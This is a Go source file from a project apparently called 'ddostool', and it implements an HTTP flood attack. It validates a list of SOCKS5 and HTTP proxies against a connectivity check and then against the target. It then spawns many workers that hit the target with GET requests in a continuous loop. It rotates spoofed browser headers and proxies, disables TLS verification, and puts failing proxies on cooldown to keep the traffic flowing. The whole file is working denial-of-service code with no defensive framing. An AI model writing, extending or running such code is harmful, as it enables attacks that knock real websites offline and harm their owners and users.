// Cr. Vanterion
package flood

import (
	"context"
	"crypto/tls"
	"errors"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/proxy"

	"ddostool/internal/preset"
	"ddostool/internal/stats"
)

const (
	PreflightURL   = "https://connectivitycheck.gstatic.com/generate_204"
	PreflightLimit = 8 * time.Second
	ReqTimeout     = 6 * time.Second
	DialTimeout    = 3 * time.Second
	TLSTimeout     = 3 * time.Second
	RespTimeout    = 3 * time.Second
	MaxRedirects   = 5
	MaxIdleConns   = 100
)

var uAs = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
}
var referers = []string{"", "", "https://www.google.com/", "https://www.facebook.com/"}

func randHeaders() http.Header {
	h := make(http.Header)
	h.Set("User-Agent", uAs[rand.Intn(len(uAs))])
	h.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	h.Set("Accept-Language", "en-US,en;q=0.9")
	h.Set("Accept-Encoding", "gzip, deflate, br")
	h.Set("Connection", "keep-alive")
	h.Set("Cache-Control", "no-cache")
	h.Set("Upgrade-Insecure-Requests", "1")
	if ref := referers[rand.Intn(len(referers))]; ref != "" {
		h.Set("Referer", ref)
	}
	return h
}

type ProxyEntry struct {
	Raw           string
	Client        *http.Client
	Transport     *http.Transport
	CooldownUntil int64
	ConsecFail    int32
	Sem           chan struct{}
}

type Runner struct {
	Target  string
	Proxies []*ProxyEntry
}

func newTransport(dialCtx func(context.Context, string, string) (net.Conn, error),
	u *url.URL) *http.Transport {
	tr := &http.Transport{
		TLSClientConfig:       &tls.Config{InsecureSkipVerify: true, NextProtos: []string{"h2", "http/1.1"}},
		ForceAttemptHTTP2:     true,
		MaxIdleConns:          MaxIdleConns,
		MaxIdleConnsPerHost:   MaxIdleConns,
		IdleConnTimeout:       60 * time.Second,
		TLSHandshakeTimeout:   TLSTimeout,
		ResponseHeaderTimeout: RespTimeout,
	}
	if u != nil {
		tr.Proxy = http.ProxyURL(u)
	}
	if dialCtx != nil {
		tr.DialContext = dialCtx
	} else {
		d := &net.Dialer{Timeout: DialTimeout, KeepAlive: 30 * time.Second}
		tr.DialContext = d.DialContext
	}
	return tr
}

func buildProxyClient(raw string) (*http.Client, *http.Transport, error) {
	s := strings.TrimSpace(raw)
	if s == "" {
		return nil, nil, errors.New("empty")
	}
	if !strings.Contains(s, "://") {
		s = "http://" + s
	}
	u, err := url.Parse(s)
	if err != nil {
		return nil, nil, err
	}
	var tr *http.Transport
	switch u.Scheme {
	case "socks5", "socks5h":
		var auth *proxy.Auth
		if u.User != nil {
			pwd, _ := u.User.Password()
			auth = &proxy.Auth{User: u.User.Username(), Password: pwd}
		}
		base, err := proxy.SOCKS5("tcp", u.Host, auth, proxy.Direct)
		if err != nil {
			return nil, nil, err
		}
		cd, ok := base.(proxy.ContextDialer)
		dial := func(ctx context.Context, n, a string) (net.Conn, error) {
			if ok {
				return cd.DialContext(ctx, n, a)
			}
			return base.Dial(n, a)
		}
		tr = newTransport(dial, nil)
	case "http", "https":
		tr = newTransport(nil, u)
	default:
		return nil, nil, errors.New("unsupported scheme: " + u.Scheme)
	}
	client := &http.Client{
		Transport: tr,
		Timeout:   ReqTimeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= MaxRedirects {
				return errors.New("too many redirects")
			}
			return nil
		},
	}
	return client, tr, nil
}

func NewRunner(target string, rawProxies []string) *Runner {
	r := &Runner{Target: target}
	per := preset.Current.FloodPerProxy
	if per <= 0 {
		per = 5
	}
	for _, raw := range rawProxies {
		c, tr, err := buildProxyClient(raw)
		if err != nil {
			continue
		}
		r.Proxies = append(r.Proxies, &ProxyEntry{
			Raw: raw, Client: c, Transport: tr,
			Sem: make(chan struct{}, per),
		})
	}
	return r
}

func (r *Runner) preflightURL(rawURL string, proxies []*ProxyEntry, lo, hi int) []*ProxyEntry {
	conc := preset.Current.PreflightConc
	if conc <= 0 {
		conc = 2000
	}
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	var mu sync.Mutex
	alive := make([]*ProxyEntry, 0, len(proxies))
	for _, p := range proxies {
		wg.Add(1)
		go func(pe *ProxyEntry) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			ctx, cancel := context.WithTimeout(context.Background(), PreflightLimit)
			defer cancel()
			req, err := http.NewRequestWithContext(ctx, "GET", rawURL, nil)
			if err != nil {
				return
			}
			req.Header = randHeaders()
			resp, err := pe.Client.Do(req)
			if err != nil {
				return
			}
			io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			if resp.StatusCode >= lo && resp.StatusCode < hi {
				mu.Lock()
				alive = append(alive, pe)
				mu.Unlock()
			}
		}(p)
	}
	wg.Wait()
	return alive
}

func (r *Runner) preflight() int {
	orig := len(r.Proxies)
	s1 := r.preflightURL(PreflightURL, r.Proxies, 200, 400)
	fmt.Printf("[flood] preflight stage1 %d/%d\n", len(s1), orig)
	if len(s1) == 0 {
		r.Proxies = nil
		return 0
	}
	s2 := r.preflightURL(r.Target, s1, 200, 500)
	fmt.Printf("[flood] preflight stage2 %d/%d\n", len(s2), len(s1))
	r.Proxies = s2
	return len(s2)
}

func (r *Runner) acquire() *ProxyEntry {
	n := len(r.Proxies)
	if n == 0 {
		return nil
	}
	now := time.Now().Unix()
	start := rand.Intn(n)
	for i := 0; i < n; i++ {
		p := r.Proxies[(start+i)%n]
		if atomic.LoadInt64(&p.CooldownUntil) > now {
			continue
		}
		select {
		case p.Sem <- struct{}{}:
			return p
		default:
		}
	}
	return nil
}

func (r *Runner) doRequest(ctx context.Context, st *stats.Job) {
	p := r.acquire()
	if p == nil {
		time.Sleep(20 * time.Millisecond)
		return
	}
	defer func() { <-p.Sem }()
	req, err := http.NewRequest("GET", r.Target, nil)
	if err != nil {
		return
	}
	req.Header = randHeaders()
	reqCtx, cancel := context.WithTimeout(ctx, ReqTimeout)
	defer cancel()
	req = req.WithContext(reqCtx)
	resp, err := p.Client.Do(req)
	st.Sent.Add(1)
	if err != nil {
		st.Errors.Add(1)
		atomic.AddInt32(&p.ConsecFail, 1)
		if atomic.LoadInt32(&p.ConsecFail) >= 3 {
			atomic.StoreInt64(&p.CooldownUntil, time.Now().Unix()+int64(5+rand.Intn(3)))
		}
		return
	}
	n, _ := io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	st.Bytes.Add(n)
	if resp.StatusCode >= 400 {
		st.Errors.Add(1)
		atomic.AddInt32(&p.ConsecFail, 1)
	} else {
		atomic.StoreInt32(&p.ConsecFail, 0)
	}
}

func (r *Runner) Run(ctx context.Context, st *stats.Job) error {
	orig := len(r.Proxies)
	alive := r.preflight()
	if alive == 0 {
		return errors.New("0 proxies alive after preflight")
	}
	workers := alive * preset.Current.FloodPerProxy
	if maxW := preset.Current.FloodWorkers; maxW > 0 && workers > maxW {
		workers = maxW
	}
	if workers < 1 {
		workers = 1
	}
	st.SetExtra(fmt.Sprintf("alive=%d/%d workers=%d", alive, orig, workers))
	fmt.Printf("[flood] alive=%d workers=%d target=%s\n", alive, workers, r.Target)
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-ctx.Done():
					return
				default:
					r.doRequest(ctx, st)
				}
			}
		}()
	}
	<-ctx.Done()
	wg.Wait()
	for _, p := range r.Proxies {
		if p.Transport != nil {
			p.Transport.CloseIdleConnections()
		}
	}
	return nil
}
